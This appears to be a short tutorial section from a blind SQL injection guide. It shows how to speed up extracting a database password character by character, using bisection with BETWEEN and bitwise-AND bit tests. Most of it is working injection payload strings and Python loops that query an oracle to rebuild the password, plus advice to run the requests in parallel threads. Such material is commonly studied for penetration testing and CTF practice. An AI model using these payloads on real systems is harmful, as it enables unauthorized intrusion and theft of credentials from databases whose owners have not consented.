# Optimizing

The naive linear search sends up to 95 requests per character. Two algorithms cut this to 7 requests per character.

---

## 1. Bisection

Repeatedly halve the 0-127 ASCII range using BETWEEN.

```sql
ASCII(SUBSTRING(password,1,1)) BETWEEN <low> AND <mid>
```

```python
print("[*] Password = ", end='')
for i in range(1, length + 1):
    low, high = 0, 127
    while low <= high:
        mid = (low + high) // 2
        if oracle(f"ASCII(SUBSTRING(password,{i},1)) BETWEEN {low} AND {mid}"):
            high = mid - 1
        else:
            low = mid + 1
    print(chr(low), end=''); sys.stdout.flush()
print()
```

Set the lower bound to 32 to restrict to printable ASCII.

---

## 2. SQL-Anding

ASCII values are 0-127 (0000000-1111111). The most significant bit is always 0, so only 7 bits need dumping. Test each bit with a bitwise-AND.

```sql
(ASCII(SUBSTRING(password,N,1)) & X) > 0    -- is the bit worth X set?
```

```python
print("[*] Password = ", end='')
for i in range(1, length + 1):
    c = 0
    for p in range(7):
        if oracle(f"ASCII(SUBSTRING(password,{i},1))&{2**p}>0"):
            c |= 2**p
    print(chr(c), end=''); sys.stdout.flush()
print()
```

---

## 3. Multithreading

With bisection the 7 requests per character are dependent and must run in order, but characters are independent and can run in separate threads.

With SQL-Anding the 7 bit-requests are independent of each other, and characters are independent too, so every request can run in parallel.
